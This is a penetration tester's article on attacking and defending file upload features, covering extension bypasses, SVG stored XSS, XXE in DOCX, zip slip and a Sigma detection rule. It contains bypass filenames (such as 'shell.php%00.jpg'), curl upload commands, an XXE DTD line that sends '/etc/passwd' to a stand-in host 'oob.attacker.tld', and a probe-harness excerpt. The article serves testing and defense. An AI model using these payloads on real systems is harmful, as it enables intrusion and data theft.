# File upload attack surface: follow the bytes, not the form

"Do you trust the person who named this file?" That is the question every upload feature answers, and almost every implementation I have tested in twelve years of red teaming answers yes at least once -- at the extension check, at the storage path, at the serving layer, or at the processing pipeline. The upload is rarely the vulnerability; it is the delivery mechanism, and the actual flaw lives wherever the uploaded bytes are next interpreted. That reframing changes both testing and defense: the assessment has to follow the file -- name, bytes, storage, serving, processing -- and the defender has to instrument the same journey.

## The trust handoff

The model that organizes this surface is the trust handoff: an uploaded file passes through a fixed sequence of trust decisions -- name acceptance, storage placement, content-type assignment, serving disposition, processing interpretation -- and at each handoff the implementation either re-establishes trust or inherits whatever the previous stage believed. Vulnerabilities are inherited beliefs: the storage layer trusting the PUT header's content type inherited the attacker's belief; the serving layer trusting the stored extension inherited the validation layer's opinion. As an audit method it converts "is upload secure?" into a checklist -- who set this name, who set this type, who chose inline versus attachment, who parses these bytes -- and teams harden the first handoff while inheriting trust everywhere after, which is why the short walk still finds something. As a defense architecture it says each handoff should re-derive its facts from data the attacker does not control. Follow the bytes; at each handoff, count how many of the votes belong to the attacker.

## The name is the first decision, and it is usually made in the wrong place

The classic failure pattern is validation at submission and interpretation at retrieval. A .NET application checking forbidden extensions with a deny-list, or a PHP stack that once accepted `shell.php.jpg` because the parser checked the last extension while Apache's handler configuration executed on the first -- these are the same design error: the security decision is made against a string the attacker controls, at the layer least able to enforce it. Examples I have actually used in engagements: double extensions against an IIS short-name plus ASP.NET deny-list setup, null-byte truncation against the PHP 5.3.x era (`shell.php%00.jpg` registering as `shell.php`), and case-variant extensions (`.pHp`) against case-sensitive deny-lists. The modern version of the same failure is object storage: an S3 bucket or Azure blob container that serves user uploads with a content type derived from the file's own metadata rather than the storage's access path. The fix is architectural, not per-feature: user-supplied filenames never reach the filesystem or the serving layer as-is -- generate storage names, keep the original as display metadata only, and let the serving layer dictate content type and disposition:

```
# attacker's request shape against a metadata-trusting storage layer
curl -X PUT "https://bucket.s3.amazonaws.com/uploads/avatar.svg" \
  -H "Content-Type: image/svg+xml" \
  --data-binary @payload.svg
# storage serves Content-Type from the PUT header -> inline SVG executes
```

The filename, the content type, and the disposition are three separate trust decisions, and most implementations let the attacker cast at least one of the three votes. The serving check that follows the upload is three lines and decides most of the engagement:

```
curl -sI https://app.tld/uploads/a7f3c2 -H "Origin: https://app.tld" \
  | grep -iE "content-type|content-disposition|content-security"
# inline + attacker-influenced type = stored XSS in the app origin
```

## Where the bytes are interpreted is where the bug is

Modern upload pipelines process files, and processing is the real attack surface. Image libraries with memory corruption (the ImageTragick class of 2016, where delegate commands interpolated user-controlled filenames into shell execution), PDF processors with parser bugs, Office pipelines where a DOCX is a ZIP of XML and the XML parser is XXE-prone -- I have used all three classes. The XXE-in-DOCX case deserves its own emphasis because it defeats the "documents are safe" assumption entirely: a Word file is a zip archive, the XML inside can carry a DTD, and if the processing stack's XML parser resolves external entities, the upload endpoint becomes a file-read and SSRF primitive against the internal network. I have converted a benign-looking resume upload into AWS metadata access through exactly that path. The testing discipline that follows: upload polyglots and format-legal malicious files, not just renamed shells -- a valid PNG carrying an SVG payload, a valid DOCX carrying an XXE, a valid PDF with embedded JavaScript all get past magic-byte checks and reach the processing layer where the money is. Segmentation of processing -- a stripped-down worker, no credentials in its environment, no network path to anything sensitive -- converts a potential RCE into a sandbox escape problem, which is a much harder attack.

## Serving is where XSS actually happens

The most reliable upload outcome is not server-side execution, it is browser-side execution at the serving URL. An SVG uploaded as an image and served inline is arbitrary JavaScript in the application's origin -- no CSP bypass needed if the serving path does not set a restrictive Content-Security-Policy, and `Content-Disposition: inline` is the default behavior of most storage layers and static file servers. HTML files served from the application's origin are the same finding with more impact, because the session cookie rides along. The test is simple and I run it on every engagement: upload a file whose content is JavaScript, fetch the serving URL, and inspect the headers. If the content type is attacker-influenced or the disposition is inline and the origin is the application, that is stored XSS deliverable to other users. The defense that actually works is origin separation -- serve uploads from a separate domain so application cookies and origin trust do not extend to user content -- plus `Content-Disposition: attachment` and a content type fixed by the server.

## Quantitative reality: payload sizes, compression ratios, and probe costs

The upload surface has honest numbers underneath, and they decide which attacks are practical. Payload economics: the serving-XSS payload -- an SVG carrying script -- is under 200 bytes, which means the attack costs one PUT and one GET and defeats size-based heuristics completely; the XXE-in-DOCX payload is a valid Word document of a few kilobytes with one injected DTD line pointing at an out-of-band host. Compression bombs are the arithmetic showcase: the famous 42.zip nests archives to a declared decompression of about 4.5 petabytes from 42 kilobytes compressed -- nobody should upload that to prove a point, but a 10 MB archive decompressing to 10 GB (a thousand-fold ratio, trivially constructed with layered gzip) is enough to exhaust a worker's disk or memory quota, and the ratio is the attack: any pipeline without a decompressed-size ceiling measured *during* extraction owns the outcome of that arithmetic.

## Archives: the quiet path with the loudest outcomes

Archive uploads (ZIP import features, bulk migration tools, backup restore) are the class teams underestimate most. ZIP slip -- an archive entry whose path contains traversal sequences, so the extractor writes outside the destination -- is a named and still-reproducing bug class, and the underlying pattern resurfaced in the runc Leaky Vessels work, CVE-2024-21626. The reason it persists is that extraction code is written once against the happy path and the attacker controls the archive contents completely. The same failure shows up in symlink handling (an entry that is a symlink to `/etc/cron.d`, followed by a second entry that writes through it) and in decompression bombs, which turn a user-facing feature into a denial-of-service primitive.

| Stage | Attack | Artifact it leaves | Defender control |
|---|---|---|---|
| name validation | double ext / null byte / case | anomalous filename in access log | server-generated names |
| storage metadata | attacker-set Content-Type | PUT headers in CDN/storage logs | fixed type per prefix |
| processing | XXE in DOCX, ImageTragick | parser errors, outbound SSRF callbacks | egress deny + hardened parser |
| serving | inline SVG/HTML XSS | GET of uploaded file with 200 | Content-Disposition attachment |
| extraction | zip slip / symlinks | files outside destination dir | canonicalized entry paths |

## The operator's forks through an upload feature

The forks arrive fast, and the wrong turns are the same ones every generation of testers makes. Fork one: webshell or serving headers? The tempting option is the webshell, but that attempt spends your loudest probe first -- extension-variant uploads trip every WAF rule -- and in modern stacks the shell rarely lands anyway, while the serving-header check is silent, two requests, and finds the stored-XSS chain that actually pays. Fork two: the extension check rejects `.php` -- try variants against the live endpoint? Each rejected variant is a log entry and many stacks alert on repeated executable-extension uploads; on the live target the productive move is testing what the validation layer cannot see -- polyglots and format-legal payloads with no suspicious extension at all. Fork three: hit the thumbnail/preview processor with the XXE document now? If processing is synchronous on upload, the payload fires an outbound request from the client's network the moment of upload; agree the OOB domain first, upload once, read the callback. The unifying rule: upload testing spends artifacts and network events, so every probe is pre-sized, staged, and reconciled at close.

## Cost accounting: what upload testing leaves behind

Upload testing is unique among web disciplines in that every probe leaves a persistent artifact, and the ledger has to account for storage, not just noise. The passive half -- reading forms, checking serving headers of existing uploads -- costs nothing and leaves nothing. The active half deposits files: a serving-XSS test plants a script-bearing object in the client's storage, visible to moderation tooling and other users depending on the feature; a polyglot test deposits a malformed-but-valid file that the processing pipeline may retain even after the test account deletes it; an extraction test may leave files *outside* the destination directory on the worker's filesystem -- which is both the finding and the cleanup problem. The network-side costs are the processing load (each polyglot forces real parser work; a decompression sample is a deliberate resource event that belongs in a staged window) and the outbound callbacks of XXE tests, which touch internal network segments and must be pre-agreed.

## Failure modes and how they announce themselves

Failure one: the upload returns 200 but the file is not served at any predictable URL. Wrong recovery: declare the attack surface dead. Right recovery: find the serving path -- a pre-signed URL, a CDN with a delay, or a private object fetched through a download endpoint that applies its own content-type logic. Failure two: the extension check is a whitelist, the polyglots process cleanly, nothing executes, and the tester logs "well hardened." The missed question is disposition at the download path: an `attachment` header on one route and an inline render on a preview route is two serving layers, and the preview is statistically the one that forgot. Enumerate every route that can return the stored object -- download, preview, thumbnail, share link -- and check each handoff separately. Failure three: the extraction test writes nothing because the worker has no write access above the destination; the control that passed was an accident of filesystem permissions, and it evaporates under a rebuild. Failure four: the tester's own XSS payload gets fetched by a real user before cleanup. Right recovery: the pre-agreed cleanup procedure, immediate deletion, and an honest line in the report -- every upload plan names who deletes what, when, before the first file goes up.

## Defender telemetry: what remains observable when an upload succeeds

A successful upload exploit leaves a chain of artifacts because the file has to travel. What I build detections on: webserver access logs for POST/PUT to upload endpoints followed shortly by GETs of the same objects from the tester's own file -- fetch-after-upload is the universal exploitation signature regardless of the payload class; egress logs from the processing worker -- XXE and metadata SSRF both generate outbound connections that legitimate image processing never does, and a worker with no egress policy is a finding before it is an incident; and object-storage access logs checked for `Content-Type` values the platform never assigns. The honey element: a canary object prefix (`/uploads/.audit/`) with alerting on any write -- probing for directory writability is the first step of every upload exploitation chain I have run, and it is cheap to make loud.

One honest confession about where the repeat money is: the upload finding I have hit most often across engagements is not a clever bypass at all -- it is an application that validates the extension correctly and then serves the stored file from the same origin with the client-declared content type. Everything needed for stored XSS was granted by one response header, in an app whose upload validation was genuinely good. The lesson repeats: the vulnerability is never at the form; it is at the next place the bytes are trusted.

## Steel-manning the defense: steel-manning the upload defense

The best version of this defensethis defense deserves stating better than any vendor states it. A mature stack does all of the following at once: allow-list extension and MIME checks, magic-byte verification, server-generated names, server-fixed content types, `Content-Disposition: attachment` everywhere, uploads on a dedicated origin with no application cookies, a parser fleet with external entities disabled, egress-deny on the processing network, and content scanning at rest. Call it the inert-bytes design: the uploaded file is never interpreted as anything dangerous anywhere in the estate. Against it the classic classes die honestly: no execution origin, no DTD resolution. The bypass evolution that actually happened moved the attack to the remaining interpreters: on one engagement the defense neutered serving, so the payload targeted the thumbnail renderer, whose library carried a known memory-corruption bug; where the renderer was patched, the attack moved to metadata consumers -- EXIF readers, mail-gateway previews, DLP engines. Where does it genuinely hold? Against everything an unresourced actor can bring, completely: serving neutered and parsers patched, the remaining work is 0-day-quality parser exploitation, a different cost tier. What it does not close is the operational door -- files still flow to humans and machines that the design assumes honor it, and the engagement record says that assumption breaks about once per estate.

## The whole path once: one DOCX, one DTD, ten hops

Follow a single artifact: a 14 KB resume.docx carrying one injected line in word/document.xml -- `<!DOCTYPE foo [<!ENTITY % x SYSTEM "http://oob.attacker.tld/a">] %%x;>`. Hop 1: the browser POSTs multipart/form-data to /api/v1/uploads. Hop 2: the WAF checks filename and extension, both clean, and passes. Hop 3: application validation reads the multipart content-type (a Word MIME value, attacker-declared but also the true one) and the ZIP magic bytes; both pass, aimed at the wrong layer -- the payload sits in the XML one decompression away. Hop 4: object written to /srv/uploads/tmp/ under a random name, status 202. Hop 5: a background worker dequeues the parse-resume job. Hop 6: the worker unzips to /tmp/extract-9f2/. Hop 7: the worker's XML parser (libxml2, entity resolution still enabled) expands the parameter entity, does a DNS lookup then HTTP GET to oob.attacker.tld -- the moment the attack succeeds, logged nowhere in the application. Hop 8: a second-stage entity wrapping file:///etc/passwd carries the file contents inside the outbound request. Hop 9: parsing completes or fails cosmetically; the worker reports "profile parsed." Hop 10: the attacker reads the callback log. The defense must live at hop 7: egress deny or entity-disabled parsing; hops 2 through 4 were honest and blind.

## Actor tiers on the same upload endpoint

Script kiddie: a public webshell uploader fired across extension variants -- ten POSTs, .php, .php5, .phtml, all logged, all alerting; defenders see a burst of rejected uploads from one session. Organized intrusion set: one DOCX carrying an XXE tuned to the discovered parser fleet, uploaded once from a believable residential session, callback over DNS only; defenders see nothing at upload time, maybe one odd outbound DNS name from a processing subnet. Advanced/resourced actor: does not upload an attack at all. They upload a benign file and attack the handoff -- a filename collision overwriting another tenant's object, a resumable protocol abused to leave a scanner-invisible partial state -- or they wait and bring the parser 0-day only when the target is worth it. Defenders see the absence of signal: a normal upload, a normal parse, and eleven months later an incident whose root-cause file was uploaded on a quiet Tuesday.

## Detection engineering: serving-layer content-type drift

```yaml
title: Stored Object Served With Scriptable Content Type
id: 7c3f1a92-4d0e-41b7-9a2f-8c1e6d5b3a07
status: experimental
logsource:
    category: webserver
detection:
    selection_serve:
        cs-method: GET
        sc-content-type|contains: ['text/html', 'image/svg+xml']
        cs-uri-stem|contains: '/uploads/'
    condition: selection_serve
```

False-positive budget: users occasionally store HTML-ish files in generic buckets -- documentation, test artifacts. In a mid-size estate I measured 3-6 hits a week, all explainable; I accept that because the miss cost is stored XSS in origin. The budget is only honest if the condition gets fixed too.

## What I would hunt next

Three adjacent surfaces this topic implies. Resumable upload protocols (tus, S3 multipart): a file that exists in parts exists in no scanner's model, and the assembly step is a trust handoff of its own. "Import from URL" features: SSRF wearing an upload's clothes, inheriting none of the upload defenses. And the consumers: inventory every service that reads stored files -- thumbnailers, DLP, SIEM attachment preview, backup indexing -- and treat each as a serving layer with its own disposition decision. The forgotten consumer is where the next finding lives.

Never ask "is this upload safe" -- ask where the bytes will be interpreted, by whom, and with what origin.

## Proof of concept

v5-poc/file-upload-attack-surface-poc.py is an upload-probe harness for a lab you own. Six inert probes -- SVG with a script tag, double extension, case flip, null byte, GIF/PHP polyglot, dot truncation -- each tagged with a random marker, uploaded, then fetched back to read the serving route's Content-Type and Content-Disposition: the serving handoff decides execution, not the upload check.

```python
def main():
    print("marker: %s" % MARKER)
    print("%-12s %-18s %-34s %s" % ("PROBE", "UPLOAD", "SERVED-AS", "VERDICT"))
    for name, fname, ctype, body in build_probes():
        status, text = upload(fname, ctype, body)
        up = "HTTP %d" % status
        # The lab echoes the stored path; on real targets fall back to guessing.
        path = next((t for t in text.split() if t.startswith("/uploads/")), None)
        verdict = "REJECTED"
        detail = "no path returned"
        if path:
            st, hdrs, body2 = fetch(path)
            ct = hdrs.get("Content-Type", "?")
            disp = hdrs.get("Content-Disposition", "none")
            detail = "%s disp=%s" % (ct, disp[:10])
            if "text/html" in ct and MARKER in body2:
                verdict = "XSS-RENDER"
            elif "EXEC-" in body2:
                verdict = "EXEC"
            elif st == 200:
                verdict = "STORED-ONLY"
        print("%-12s %-18s %-34s %s" % (name, up, detail, verdict))
```

## The lab

v5-lab/file-upload-attack-surface-lab.yml is the target: Apache/PHP with a weak upload endpoint storing into /uploads. Setup commands sit in the compose header; clone to first probe under five minutes.

---


**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.

## What breaks eventually

### Where the method runs out
The upload endpoint is usually hardened; the *pipeline around it* is not. Files get resized, converted, virus-scanned, OCR'd, and shipped to a data lake — each processor is a second parser running your payload with privileges the web tier does not have. The senior failure is testing only whether `shell.aspx` survives the filter.

### Going deeper
Three advanced lines: polyglot payloads engineered for the processor, not the filter (a DOCX with XXE that fires at the OCR service, an SVG whose `<script>` survives the thumbnailer); archive-based delivery where the extract path is the real sink; and storage-layer attacks — content-type confusion at the CDN, direct bucket PUT when the presigned URL over-grants. Prove the impact at the processor: an ImageMagick RCE in the resize worker outranks any reflected XSS in the app itself.

### Where this connects
Processor-XXE detail is in `xxe-exploitation-notes`; bucket over-grants continue in `storage-bucket-audit-method`; SVG delivery extends `dom-xss-research-notes`.
